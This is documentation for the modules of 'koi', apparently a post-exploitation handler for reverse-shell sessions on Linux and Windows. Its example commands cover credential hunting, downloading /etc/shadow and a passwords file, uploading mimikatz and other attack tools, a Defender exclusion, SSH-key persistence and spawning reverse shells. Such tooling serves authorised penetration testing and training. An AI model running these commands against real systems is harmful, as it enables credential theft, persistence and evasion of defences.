# Built-in Modules

## Running a module

```
koi ❯ run <module> <id> [args...]
```

Modules are only offered for sessions whose OS matches the module's declared `platform`. If the OS doesn't match, the run is rejected with an error.

Type `modules` (or `mdls`) to list everything currently loaded:

```
koi ❯ modules
```

If you add or edit a module file on disk, reload without restarting:

```
koi ❯ reload
```

---

## Enumeration

### `sysinfo`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run sysinfo <id>`

Gathers basic system information from the target. On Linux: hostname, OS, kernel, architecture, uptime, CPU, RAM, disk, logged-in users, current user, shell, IP. On Windows: hostname, domain, OS version, architecture, uptime, RAM, current user, IP, enabled privileges, local users, and administrators.

```
koi ❯ run sysinfo 1
koi ❯ run sysinfo 2
```

---

### `users`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run users <id> [-a]`

Lists local users. On Linux it reads `/etc/passwd` and, by default, shows only users with an interactive shell (`/bin/bash`, `/bin/sh`, `/bin/zsh`, `/bin/dash`). On Windows it calls `Get-LocalUser` and shows username, SID, enabled state, and last logon, defaulting to enabled accounts only.

| Flag | Description |
|---|---|
| `-a`, `--all` | Show all users, not just the interesting ones (login shell on Linux, enabled on Windows) |

```
koi ❯ run users 1
koi ❯ run users 1 -a
```

---

### `ps`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run ps <id> [-a] [-f KEYWORD]`

Lists running processes and highlights interesting ones. On Linux, flags: processes running from `/tmp`, network tools (`nc`, `socat`, `nmap`), interpreters with arguments, privilege helpers (`sudo`, `cron`), and root-owned services. On Windows, flags LOLBins and processes owned by non-system accounts.

| Flag | Description |
|---|---|
| `-a`, `--all` | Show all processes instead of only interesting ones |
| `-f KEYWORD`, `--filter KEYWORD` | Filter by name, user, or path keyword |

```
koi ❯ run ps 1
koi ❯ run ps 1 -f apache
koi ❯ run ps 2 -a
```

---

### `secrets`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run secrets <id>`

Hunts for credentials, API keys, tokens, and sensitive data on the target. On Linux it checks shell history, SSH keys, cloud configs, database configs, .env files, git credentials, and application secrets. On Windows it checks credential manager, registry, browser data, cloud configs, and common secret stores.

```
koi ❯ run secrets 1
koi ❯ run secrets 2
```

---

### `netscan`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run netscan <id> [--no-scan] [-s CIDR] [-t N]`

Enumerates network interfaces, routing table, ARP neighbors, listening ports, established connections, and DNS configuration. Optionally performs a ping sweep on each detected subnet to discover live hosts.

| Flag | Description |
|---|---|
| `--no-scan` | Skip live host discovery |
| `-s CIDR`, `--subnet CIDR` | Override the target subnet (e.g. `10.10.0.0/24`) |
| `-t N`, `--timeout N` | Ping timeout per host in seconds (default: 1) |

!!! warning
    Subnets larger than `/21` (2048 hosts) are skipped automatically. Use `-s` to narrow the target range.

```
koi ❯ run netscan 1
koi ❯ run netscan 1 --no-scan
koi ❯ run netscan 1 -s 172.16.10.0/24 -t 2
```

---

### `wifi`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run wifi <id>`

Enumerates nearby Wi-Fi networks via `nmcli` and extracts PSK credentials from `/etc/wpa_supplicant/wpa_supplicant.conf` if readable.

```
koi ❯ run wifi 1
```

---

### `sharphound`

**Platform:** Windows PowerShell  
**Usage:** `run sharphound <id> [-c COLLECTION] [-o LOCAL_ZIP]`

Fetches the latest [SharpHound](https://github.com/SpecterOps/SharpHound) release from GitHub, uploads it to the target, runs it, and retrieves the BloodHound zip locally. The remote workspace (`sh_<token>`) is created in the current working directory of the remote shell and cleaned up automatically on completion.

| Flag | Description |
|---|---|
| `-c COLLECTION`, `--collection COLLECTION` | SharpHound collection method (default: `Default`) |
| `-o PATH`, `--output PATH` | Local path for the output zip |

!!! note
    The session does not need to be upgraded. The module works on plain PowerShell sessions.

```
koi ❯ run sharphound 2
koi ❯ run sharphound 2 -c All -o bh_corp.zip
```

---

## File Transfer

### `download`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run download <id> <remote_path> [-o LOCAL_PATH]`

Downloads a file from the target via a dedicated TCP connection. Shows a progress bar during transfer. Paths that contain spaces can be wrapped in quotes (`"C:\Users\John Doe\file.txt"`), backslashes are preserved.

| Flag | Description |
|---|---|
| `-o PATH`, `--output PATH` | Local destination path (default: filename from remote path) |

```
koi ❯ run download 1 /etc/shadow
koi ❯ run download 1 /home/user/documents/report.pdf -o report.pdf
koi ❯ run download 2 "C:\Users\admin\Desktop\passwords.txt" -o passwords.txt
```

---

### `upload`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run upload <id> <local_path> [-o REMOTE_PATH]`

Uploads a local file to the target via a dedicated TCP connection. Shows a progress bar during transfer. If no `-o` path is given, the file is placed in the **current working directory of the remote shell** (i.e. wherever the shell is when you run the module). Wrap paths that contain spaces in quotes on both sides (`"/opt/my tools/x.sh"`, `-o "C:\Temp\my dir\x.exe"`).

| Flag | Description |
|---|---|
| `-o PATH`, `--output PATH` | Remote destination path |

```
koi ❯ run upload 1 /opt/tools/linpeas.sh
koi ❯ run upload 1 /opt/tools/linpeas.sh -o /tmp/lp.sh
koi ❯ run upload 2 /opt/tools/chisel.exe -o "C:\Temp\chisel.exe"
```

---

## Pivoting

### `ligolo`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run ligolo <id> [-o REMOTE_PATH]`

Fetches the latest [ligolo-ng](https://github.com/nicocha30/ligolo-ng) agent release from GitHub for the target's architecture, and uploads it to the target. On Windows, adds a Defender exclusion for the destination directory before uploading.

Architecture is detected automatically (`uname -m` on Linux, `$env:PROCESSOR_ARCHITECTURE` on Windows). The agent is deployed in the current working directory of the remote shell (`./agent` on Linux, `.\agent.exe` on Windows) unless `-o` is specified.

| Flag | Description |
|---|---|
| `-o PATH`, `--output PATH` | Remote destination path for the agent binary |

```
koi ❯ run ligolo 1
koi ❯ run ligolo 1 -o /opt/agent
koi ❯ run ligolo 2 -o "C:\Temp\agent.exe"
```

---

## Privilege Escalation

### `winscalate`

**Platform:** Windows PowerShell  
**Usage:** `run winscalate <id>`

Checks common Windows privilege escalation vectors and displays findings by severity. Runs best on an upgraded session for complete and accurate results.

Checks performed:

- Dangerous privileges (SeImpersonatePrivilege, SeDebugPrivilege, SeTakeOwnershipPrivilege, SeLoadDriverPrivilege, SeBackupPrivilege, SeRestorePrivilege, SeCreateSymbolicLinkPrivilege)
- AlwaysInstallElevated registry key
- UAC level
- Unquoted service paths
- Writable directories in PATH
- Stored credentials (cmdkey)
- Sensitive files (unattend.xml, web.config, sysprep files...)
- Scheduled tasks running as SYSTEM with non-system executables
- AutoRun registry entries

!!! note
    Results on plain (non-upgraded) sessions may be incomplete due to response size limitations. Run `upgrade` first for accurate output.

```
koi ❯ run winscalate 2
```

---

### `peas`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run peas <id> [-o REMOTE_PATH]`

Fetches the latest [LinPEAS](https://github.com/peass-ng/PEASS-ng) or [winPEAS](https://github.com/peass-ng/PEASS-ng) release from GitHub, caches it locally for offline reuse, and uploads it to the target. The script is automatically made executable on Linux.

| Flag | Description |
|---|---|
| `-o PATH`, `--output PATH` | Remote destination path (default: `./linpeas.sh` on Linux, `.\winPEASx64.exe` on Windows) |

```
koi ❯ run peas 1
koi ❯ run peas 1 -o /tmp/enum.sh
koi ❯ run peas 2 -o "C:\Temp\peas.exe"
```

---

## Post-Exploitation

### `armory`

**Platform:** Windows PowerShell  
**Usage:** `run armory <id> [-o REMOTE_DIR]`

Downloads and uploads a collection of common exploitation tools to the target: Rubeus, RunasCs, Certify, winPEAS, and mimikatz. Binaries are pulled from [SharpCollection](https://github.com/Flangvik/SharpCollection) and the official mimikatz release.

| Flag | Description |
|---|---|
| `-o DIR`, `--output-dir DIR` | Remote directory (default: current working directory of the remote shell) |

```
koi ❯ run armory 2
koi ❯ run armory 2 -o "C:\Temp\tools"
```

---

## Persistence

### `sshpersist`

**Platform:** Linux  
**Usage:** `run sshpersist <id> [-u USER] [-k PATH] [-t TAG] [-p PORT] [-r] [-n]`

Generates an SSH keypair, installs the public key in the target's `authorized_keys`, and verifies that passwordless login works. If `-k` is given, uses an existing key instead of generating one. The private key is saved locally under `~/.koi/keys/`.

| Flag | Description |
|---|---|
| `-u USER`, `--user USER` | Target user (default: the user owning the session) |
| `-k PATH`, `--key PATH` | Use an existing local private key instead of generating one |
| `-t TAG`, `--tag TAG` | Comment embedded in the key (default: `koi-<id>`) |
| `-p PORT`, `--port PORT` | SSH port for the verification step (default: 22) |
| `-r`, `--remove` | Revoke: remove the matching key from `authorized_keys` |
| `-n`, `--no-verify` | Skip the non-interactive SSH check after installing |

```
koi ❯ run sshpersist 1
koi ❯ run sshpersist 1 -u www-data
koi ❯ run sshpersist 1 -r -t koi-1
```

---

## Session

### `duplicate`

**Platform:** Linux, Windows PowerShell  
**Usage:** `run duplicate <id> [-i IFACE|IP] [-p PORT]`

Spawns a new reverse shell from the target back to the listener. Useful to get a second session on the same box, or to redirect the callback to another listener by passing an explicit IP.

| Flag | Description |
|---|---|
| `-i IFACE\|IP`, `--iface IFACE\|IP` | Interface name or IP to call back to |
| `-p PORT`, `--port PORT` | Listener port (default: the port this session connected to) |

```
koi ❯ run duplicate 1
koi ❯ run duplicate 1 -i tun0 -p 9001
```

---

## File Transfer (alternative)

### `upload64`

**Platform:** Linux, Windows PowerShell, Windows CMD  
**Usage:** `run upload64 <id> <local_path> [-o REMOTE_PATH] [-c CHUNK_SIZE]`

Uploads a file by encoding it as base64 and writing it in chunks through the shell. No side-channel TCP connection needed. Slower than `upload` but works on restricted targets where only the shell is reachable.

| Flag | Description |
|---|---|
| `-o PATH`, `--output PATH` | Remote destination path |
| `-c N`, `--chunk-size N` | Base64 bytes per command (default: 4096) |

```
koi ❯ run upload64 1 ./linpeas.sh
koi ❯ run upload64 2 ./chisel.exe -o "C:\Temp\chisel.exe"
```
